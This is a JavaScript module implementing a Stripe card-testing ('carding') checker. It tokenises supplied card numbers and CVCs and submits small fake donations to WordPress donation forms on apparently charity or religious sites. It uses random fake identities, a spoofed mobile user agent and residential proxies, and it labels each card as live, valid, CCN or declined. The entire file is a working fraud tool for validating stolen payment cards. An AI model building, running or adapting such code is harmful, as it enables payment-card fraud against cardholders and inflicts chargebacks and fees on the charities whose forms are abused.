import { check, Problem, requiredText } from './input.js';
import { isAllowedIssuer } from './cards.js';

const MOBILE_UA =
  'Mozilla/5.0 (Linux; Android 15; SM-S931B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36';

function resolveGateways(env = process.env) {
  const gateways = {};
  const breslovKey = env.STRIPE_PUBLISHABLE_KEY?.trim();
  const breslovUrl = env.STRIPE_CHARGE_URL?.trim();
  if (breslovKey && breslovUrl) {
    const bodhiStyle = breslovUrl.includes('bodhicitta-vihara.com');
    gateways.breslov = {
      publishableKey: breslovKey,
      chargeUrl: breslovUrl,
      useStripeCookies: true,
      buildCharge: ({ identity, token, amount }) => {
        const payload = {
          action: 'wp_full_stripe_payment_charge',
          formName: bodhiStyle ? 'Donation' : 'Donate',
          fullstripe_name: identity.name,
          fullstripe_email: identity.email,
          fullstripe_custom_amount: amount,
          stripeToken: token,
        };
        if (bodhiStyle) {
          Object.assign(payload, {
            amount: 0,
            isCustom: 1,
            formDoRedirect: 1,
            showAddress: 0,
            sendEmailReceipt: 1,
            formRedirectPostID: 1556,
          });
        }
        return payload;
      },
    };
  }
  const bodhiKey = env.STRIPE_BODHI_PUBLISHABLE_KEY?.trim();
  const bodhiUrl = env.STRIPE_BODHI_CHARGE_URL?.trim();
  if (bodhiKey && bodhiUrl) {
    gateways.bodhicitta = {
      publishableKey: bodhiKey,
      chargeUrl: bodhiUrl,
      useStripeCookies: false,
      buildCharge: ({ identity, token, amount }) => ({
        action: 'wp_full_stripe_payment_charge',
        formName: 'Donation',
        isCustom: amount,
        formDoRedirect: 1,
        showAddress: 0,
        sendEmailReceipt: 1,
        fullstripe_name: identity.name,
        fullstripe_email: identity.email,
        fullstripe_custom_amount: amount,
        stripeToken: token,
      }),
    };
  }
  return gateways;
}

function randomIdentity() {
  const pick = len => {
    const chars = 'abcdefghijklmnopqrstuvwxyz';
    return Array.from({ length: len }, () => chars[Math.floor(Math.random() * chars.length)]).join('');
  };
  const first = pick(6);
  const last = pick(6);
  return { name: `${first}+${last}`, email: `${first}.${last}@gmail.com` };
}

const CCN_ERROR_CODES = new Set(['incorrect_cvc', 'invalid_cvc']);
const CCN_TEXT_FRAGMENTS = [
  'security code',
  'incorrect_cvc',
  'invalid_cvc',
  'incorrect cvc',
  'cvc_check',
  'verification code',
];

function legacyGenericDeclineMessage(message) {
  const lowered = String(message || '').toLowerCase();
  if (lowered.includes('security code')) return false;
  if (lowered.includes('incorrect_number') || lowered.includes('invalid number')) return false;
  if (lowered.includes('expired')) return false;
  if (lowered.includes('insufficient') && lowered.includes('fund')) return false;
  return (
    lowered.includes('your card was declined') ||
    (lowered.includes('there was an error processing your payment') && lowered.includes('declined'))
  );
}

export function resolveOutcome(
  chargeText,
  { cvcCheck = null, tokenErrorCode = null, chargeMessage = null, legacyGenericCcn = false } = {},
) {
  const text = String(chargeText).toLowerCase();
  if (text.includes('true') || text.includes('payment successful')) return 'live';
  if (text.includes('purchase') || text.includes('funds')) return 'valid';
  if (tokenErrorCode && CCN_ERROR_CODES.has(tokenErrorCode)) return 'ccn';
  if (cvcCheck === 'fail') return 'ccn';
  if (CCN_TEXT_FRAGMENTS.some(fragment => text.includes(fragment))) return 'ccn';
  if (
    legacyGenericCcn &&
    cvcCheck !== 'pass' &&
    legacyGenericDeclineMessage(chargeMessage ?? chargeText)
  ) {
    return 'ccn';
  }
  if (text.includes('declined')) return 'declined';
  return 'declined';
}

let proxyDispatcherPromise;

// Residential proxies commonly block *.stripe.com (403 after CONNECT), so send
// Stripe API calls direct and proxy only the gateway/charge call. Override with
// STRIPE_PROXY_ALL=1 when the proxy allows Stripe.
function isStripeHost(url) {
  try {
    const host = new URL(url).hostname.toLowerCase();
    return host === 'stripe.com' || host.endsWith('.stripe.com');
  } catch {
    return false;
  }
}

async function proxyDispatcher(url, env) {
  const proxyUrl = env.STRIPE_PROXY_URL?.trim() || env.PROXY_URL?.trim();
  if (!proxyUrl) return undefined;
  const allowStripe = ['1', 'true', 'yes'].includes((env.STRIPE_PROXY_ALL ?? '').trim().toLowerCase());
  if (isStripeHost(url) && !allowStripe) return undefined;
  if (!proxyDispatcherPromise) {
    proxyDispatcherPromise = import('undici')
      .then(({ ProxyAgent }) => new ProxyAgent(proxyUrl))
      .catch(() => undefined);
  }
  return proxyDispatcherPromise;
}

async function postForm(url, data, headers, cookie, env = process.env) {
  const header = { ...headers };
  if (Object.keys(data).length > 0) {
    header['content-type'] = 'application/x-www-form-urlencoded';
  }
  if (cookie) header.cookie = cookie;

  const init = {
    method: 'POST',
    headers: header,
    signal: AbortSignal.timeout(25_000),
    redirect: 'error',
  };
  if (Object.keys(data).length > 0) {
    init.body = new URLSearchParams(data);
  }

  const dispatcher = await proxyDispatcher(url, env);
  if (dispatcher) init.dispatcher = dispatcher;

  const response = await fetch(url, init);
  const raw = await response.text();
  let message = raw;
  try {
    const parsed = JSON.parse(raw);
    if (parsed && typeof parsed === 'object' && 'msg' in parsed) {
      message = parsed.msg;
    } else if (parsed !== null && parsed !== undefined) {
      message = String(parsed);
    }
  } catch {
    /* plain text */
  }
  return { ok: response.ok, text: raw, message };
}

export async function stripeCheck(payload, env = process.env) {
  const gateways = resolveGateways(env);
  const gatewayName = payload.gateway ?? 'breslov';
  const gateway = gateways[gatewayName];
  check(
    gateway,
    gatewayName === 'breslov'
      ? 'Set STRIPE_PUBLISHABLE_KEY and STRIPE_CHARGE_URL (legacy site keys are expired).'
      : 'Set STRIPE_BODHI_PUBLISHABLE_KEY and STRIPE_BODHI_CHARGE_URL, or use gateway breslov.',
  );

  const number = requiredText(String(payload.number ?? ''), 'number', 19).replace(/\D/g, '');
  const expMonth = requiredText(String(payload.expMonth ?? ''), 'expMonth', 2);
  const expYear = requiredText(String(payload.expYear ?? ''), 'expYear', 4);
  const cvc = requiredText(String(payload.cvc ?? ''), 'cvc', 4).replace(/\D/g, '');
  check(isAllowedIssuer(number), 'Unsupported card issuer prefix.');

  const amount = Number(payload.amount ?? 1);
  check(Number.isInteger(amount) && amount > 0 && amount <= 999, 'amount must be 1-999.');

  const identity = randomIdentity();
  const started = performance.now();

  const fingerprint = await postForm(
    'https://m.stripe.com/6',
    {},
    { 'user-agent': MOBILE_UA, accept: 'application/json, text/plain, */*' },
    null,
    env,
  );

  let guid;
  let muid;
  let sid;
  try {
    const parsed = JSON.parse(fingerprint.text);
    guid = parsed.guid;
    muid = parsed.muid;
    sid = parsed.sid;
  } catch {
    throw new Problem('Could not obtain Stripe fingerprint.', 502);
  }

  const tokenRes = await postForm(
    'https://api.stripe.com/v1/tokens',
    {
      guid,
      muid,
      sid,
      key: gateway.publishableKey,
      'card[name]': identity.name,
      'card[number]': number,
      'card[exp_month]': expMonth,
      'card[exp_year]': expYear,
      'card[cvc]': cvc,
    },
    {
      'user-agent': MOBILE_UA,
      accept: 'application/json',
      origin: 'https://js.stripe.com',
      referer: 'https://js.stripe.com/',
    },
    null,
    env,
  );
  let token;
  let brand;
  let country;
  let funding;
  let cvcCheck;
  let clientIp;
  try {
    const parsed = JSON.parse(tokenRes.text);
    if (!parsed.id) {
      const err = parsed.error;
      const detail = err?.message
        ? [err.message, err.code].filter(Boolean).join(': ')
        : tokenRes.text.slice(0, 300);
      if (err?.code && CCN_ERROR_CODES.has(err.code)) {
        return {
          outcome: 'ccn',
          message: detail,
          brand: err.card?.brand,
          country: err.card?.country,
          funding: err.card?.funding,
          clientIp: null,
          gateway: gatewayName,
          elapsedMs: Math.round(performance.now() - started),
          card: { number, expMonth, expYear, cvc },
        };
      }
      throw new Problem(`Stripe token: ${detail}`, 502);
    }
    token = parsed.id;
    brand = parsed.card?.brand;
    country = parsed.card?.country;
    funding = parsed.card?.funding;
    cvcCheck = parsed.card?.cvc_check ?? null;
    clientIp = parsed.client_ip ?? null;
  } catch (error) {
    if (error instanceof Problem) throw error;
    throw new Problem('Invalid token response.', 502);
  }

  const cookies = gateway.useStripeCookies ? `stripe_mid=${muid}; stripe_sid=${sid}` : null;
  const chargeRes = await postForm(
    gateway.chargeUrl,
    gateway.buildCharge({ identity, token, amount }),
    {
      'user-agent': MOBILE_UA,
      accept: 'application/json, text/javascript, */*; q=0.01',
      origin: new URL(gateway.chargeUrl).origin,
    },
    cookies,
    env,
  );

  const legacyGenericCcn =
    (env.STRIPE_LEGACY_CCN ?? '').trim().toLowerCase() !== '0' &&
    gateway.chargeUrl.includes('bodhicitta-vihara.com');

  return {
    outcome: resolveOutcome(chargeRes.text, {
      cvcCheck,
      chargeMessage: chargeRes.message,
      legacyGenericCcn,
    }),
    message: chargeRes.message,
    brand,
    country,
    funding,
    clientIp,
    gateway: gatewayName,
    elapsedMs: Math.round(performance.now() - started),
    card: { number, expMonth, expYear, cvc },
  };
}